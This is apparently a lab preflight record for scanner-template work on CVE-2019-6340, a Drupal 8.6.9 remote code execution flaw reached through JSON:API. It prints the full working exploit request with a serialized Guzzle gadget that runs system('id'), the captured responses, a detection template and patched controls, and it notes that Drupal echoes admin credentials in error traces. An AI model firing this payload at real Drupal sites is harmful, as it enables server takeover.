# GĐ4 — JSON:API PREFLIGHT for CVE-2019-6340 (D-114) — 2026-11-26

**Status: PREFLIGHT / signal + control capture only.** No benchmark, no promote, no
mapping/contract/catalog/template change, no freeze, no commit. The REST vector's derived
template (`520cca13…`) and its `7fq` result are untouched; this record adds the **second
delivery path** (JSON:API) requested by **D-114 (ACCEPTED 2026-11-26)**.

- Date/window: 2026-11-26 ~04:05–04:25Z (lab was rebooted ~03:47Z; all case containers were
  re-verified `Up` before the run).
- Targets (loopback only): `dnw` (8.6.9 REST-off / JSON:API-on), `gc9` (8.6.9 both-off),
  `9j6` (8.6.10 fixed, REST-on), `7fq` (8.6.9 REST-on / JSON:API-off) + one **non-scored**
  dev clone `gd4pf-d8610` (8.6.10) temporarily with `jsonapi` on, as the fixed-deserializer
  control.
- Credential: the lab D8 admin (HTTP Basic), resolved from the store outside the repo. The
  value never appears in this record or in any workspace file (see §4 — the response body
  echoes it, so every capture here is redacted).
- RCE: only `system("id")` inside the approved Guzzle `FnStream`/`HandlerStack` gadget
  (`gadget-id.txt`, sha256 `8f0f7f899c32cb4bc2e3216fbd6b0cc73f73d1e84dd580de2ce0e28812770d74`).
  No `/bin/sh`, no `sh -c`, no CGI, no redirection, no second request.

---

## 1. Exact request that fires the JSON:API vector (dnw, 8.6.9)

```
POST /jsonapi/node/article HTTP/1.1
Host: 127.0.0.1:19014                     # direct container loopback port (gate/ingress not needed)
Content-Type: application/vnd.api+json
Accept: application/vnd.api+json
Authorization: Basic <redacted:D110>      # injected at dispatch time; never in a file
Content-Length: <len>

{"data":{"type":"node--article","attributes":{"title":"rq-gd4-jsonapi-dnw","field_link":{"uri":"http://example.com/rq-gd4-jsonapi","options":"O:24:\"GuzzleHttp\\Psr7\\FnStream\":1:{s:9:\"_fn_close\";a:2:{i:0;O:23:\"GuzzleHttp\\HandlerStack\":3:{s:32:\"\\u0000GuzzleHttp\\HandlerStack\\u0000handler\";s:2:\"id\";s:30:\"\\u0000GuzzleHttp\\HandlerStack\\u0000stack\";a:1:{i:0;a:2:{i:0;s:6:\"system\";i:1;s:1:\"x\";}}s:31:\"\\u0000GuzzleHttp\\HandlerStack\\u0000cached\";b:0;}i:1;s:7:\"resolve\";}}"}}}}
```

(One line on the wire; the NUL bytes of the PHP-serialized private properties are JSON-escaped
as `\u0000` by `json.dumps`, exactly as in `payload.json` of each case directory.)

**Shape facts (measured, differ from the HAL vector):**

| element | value | note |
|---|---|---|
| path | `/jsonapi/node/article` | collection route of contrib `drupal/jsonapi` 8.x-1.24; **no** `?_format=` query |
| `Content-Type` / `Accept` | `application/vnd.api+json` | JSON:API's own media type; HAL headers are rejected/irrelevant |
| `data.type` | `node--article` | JSON:API resource type |
| `attributes.field_link` | **single object** `{uri, options}` | HAL used a **list** of link items + `_links.type.href`; JSON:API takes the field value directly. The `options` string is the serialized gadget. |
| `_links.type.href` | **not used** | no origin-dependent URL inside the body |
| auth | HTTP Basic admin | content-creation route requires an authenticated creator (D-015); without it the request is 403 and the trace still prints `id` (see note) |
| matcher | `uid=` + `gid=` + `groups=` (AND) **and** status `500` | status 200 would never match; D-015: success is the out-of-band `id` output, which here is rendered inside the 500 body |

Node-creation side effect: **none** in any run (validation fails before persist; the gadget runs
in the destructor at shutdown). `node_field_data` stayed 2/2/2/1 on dnw/gc9/7fq/9j6 and 1 on the
dev clone; no `rq-gd4-*` title, no marker file.

---

## 2. Results — positive and controls

| case | state | HTTP | `uid=` line | verdict |
|---|---|---|---|---|
| `dnw` | 8.6.9, REST off, **JSON:API on** | **500** | **`uid=33(www-data) gid=33(www-data) groups=33(www-data)`** | **MATCH (impact confirmed)** |
| `dev-8610-jsonapi` | 8.6.10 + contrib jsonapi 8.x-1.24 (non-scored) | 500 | none | **no-match (fixed deserializer)** |
| `gc9` | 8.6.9, both off | 404 (Drupal page) | none | no-match (route absent) |
| `9j6` | 8.6.10 fixed, REST on, JSON:API off | 404 (Drupal page) | none | no-match (route absent) |
| `7fq` | 8.6.9, REST on, JSON:API off | 404 (Drupal page) | none | no-match (route absent) |

The **discriminating pair for the deserializer fix is `dnw` vs `dev-8610-jsonapi`**: both reach
the same JSON:API error path (same `Invalid values given … Map::setValue(Object(GuzzleHttp\Psr7\FnStream))`
trace, same `HandlerStack` in the body), but only the 8.6.9 target emits the `id` output. The
`gc9`/`9j6`/`7fq` 404s are route-absence controls, **not** patch controls — do not use them as
evidence that 8.6.10 blocks the gadget.

### 2.1 `dnw` — raw response (decisive lines; full redacted body in `dnw/`)

```
HTTP/1.1 500 Internal Server Error
Content-Type: application/vnd.api+json
X-Generator: Drupal 8 (https://www.drupal.org)
X-Powered-By: PHP/7.2.15

{"errors":[{"title":"Internal Server Error","status":500,"detail":"Invalid values given. Values
must be represented as an associative array.", … "meta":{"exception":"InvalidArgumentException:
Invalid values given. … in /var/www/html/core/lib/Drupal/Core/TypedData/Plugin/DataType/Map.php:76 …
#0 … Map->setValue(Object(GuzzleHttp\Psr7\FnStream), false) … #11 … Drupal\jsonapi\Controller\
EntityResource->validate(Object(Drupal\node\Entity\Node)) …"}}]}uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

(JSON shown wrapped; the actual body is one line, 31 845 redacted bytes, ending with the `uid=`
line **after** the JSON error object.)

### 2.2 Fixed control — `gd4pf-d8610` (8.6.10) + jsonapi on

```
HTTP/1.1 500 Internal Server Error
Content-Type: application/vnd.api+json
… same "Invalid values given … Map::setValue(Object(GuzzleHttp\Psr7\FnStream))" trace …
… and no uid=/gid=/groups= anywhere in the 31 819-byte redacted body.
```

### 2.3 Route-absence controls — `gc9` / `9j6` / `7fq`

```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8
… Drupal "Page not found" page (17 832 bytes), no uid=
```

---

## 3. For the engineer — final request shape for the derived JSON:API template

```yaml
id: CVE-2019-6340-jsonapi
info:
  name: Drupal - CVE-2019-6340 JSON:API link-field deserialization (derived)
http:
  - method: POST
    path:
      - '{{BaseURL}}/jsonapi/node/article'
    headers:
      Content-Type: application/vnd.api+json
      Accept: application/vnd.api+json
    body: '{"data":{"type":"node--article","attributes":{"title":"rq-gd4-jsonapi-node","field_link":{"uri":"http://example.com/rq-gd4-jsonapi","options":"<gadget-id 8f0f7f89…>"}}}}'
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words: ["uid=", "gid=", "groups="]
        condition: and
      - type: status
        status: [500]
```

- **No `Authorization` in the template.** The credential is injected at dispatch time
  (`runtime/auth_nuclei.py`, sha-scoped to this artifact, D-111 ruling 3).
- The body contains **no `{{BaseURL}}`**: the link URI is a constant example URL, unlike the
  HAL template's `_links.type.href`.
- `title` must start with `rq-gd4-` if the lab restore helper is to find a node (no node was
  created in this preflight, but keep the convention).
- Matcher must keep **both** the body tokens and status 500; a 404/406/403 never matches.

### 3.1 Safety finding that must be fixed before this template runs in v2-on

Drupal 8.6.9's JSON:API exception response **echoes the whole request** — including
`Authorization: Basic <token>` and `Php-Auth-Pw: <password>` — inside the `meta.exception`
trace. Measured: the raw `dnw` body (31 900 B) contains the credential (11 `Php-Auth-Pw:` echoes).
The workspace copies here were **redacted at capture time** (`response-body.redacted.txt`,
`dbf41718…`; the raw file stays on the lab, hash `deac2780…`).

For the scanner path, the nuclei runner's excerpt/raw dump (`rr/http/...`) is written by nuclei
and is **not** passed through the live adapter's `auth_redactions`; `runtime.policy.redact()`
catches `Authorization:` and `Basic <token>` by pattern, but **not `Php-Auth-Pw: <password>`**.
Consequences for the future template:

1. The nuclei excerpt/raw must redact the resolved credential value (pass `secrets=` /
   `auth_redactions` into the nuclei excerpt path, like `adapters/live.py` does), or add a
   `Php-Auth-Pw` pattern to `_REDACTION_PATTERNS`; otherwise the admin password lands in the
   model-visible excerpt and in the run artifacts.
2. Until that is fixed, the JSON:API template is **not safe to run under v2-on** even though the
   request/response shape is correct. This is a code/infra change for the engineer, not a lab
   or template-content decision.

---

## 4. Restore and safety

| item | state |
|---|---|
| nodes `rq-gd4-*` | 0 on dnw/gc9/7fq/9j6 and on the dev clone |
| marker `/tmp/rq-c1-poc-marker` | ABSENT everywhere |
| dev clone `gd4pf-d8610` | `jsonapi` uninstalled (`jsonapi=off`), caches invalidated, container + `gd4pf-db` stopped |
| temp files | removed (`_gd4_*`, `/tmp/*.php`, payload temp) |
| credentials in workspace | 0 hits for the password, base64 token, `Basic <token>`; all captures redacted |
| ports | direct container loopback ports only; no `0.0.0.0`; no tunnel needed |
| CGI | none enabled |

**Note on the 403-with-uid observation from P4:** the deserialization gadget fires **before**
entity access, so an unauthenticated or throttled request can still print `id` in a 403. That is
why the template must be run with a valid credential and why the control pair uses the fixed
deserializer (8.6.10) rather than an auth failure.

---

## 5. Artifact index and hashes

```
offline-review/gd4-jsonapi-preflight-2026-11-26/
├── GD4-JSONAPI-PREFLIGHT-2026-11-26.md   (this report)
├── scripts/{jsonapi-post.sh, redact_capture.py, finalize-captures.sh, gadget-id.txt}
├── dnw/{request.redacted.txt, response-head.redacted.txt, response-body.redacted.txt, status.txt, payload.json, hashes.txt}
├── dev-8610-jsonapi/… same
├── gc9/…, 9j6/…, 7fq/… same
└── SHA256SUMS
```

| case | status | body (raw sha) | body (redacted sha) | uid lines |
|---|---|---|---|---|
| dnw | 500 | `deac2780…` | `dbf41718…` | 1 |
| dev-8610-jsonapi | 500 | `ec4896db…` | `a4a9982c…` | 0 |
| gc9 | 404 | `6049189e…` | `6049189e…` | 0 |
| 9j6 | 404 | `2884553c…` | `2884553c…` | 0 |
| 7fq | 404 | `6049189e…` | `6049189e…` | 0 |

Gadget pin: `8f0f7f899c32cb4bc2e3216fbd6b0cc73f73d1e84dd580de2ce0e28812770d74`
(`scripts/gadget-id.txt`; byte-identical to the REST preflight's gadget).
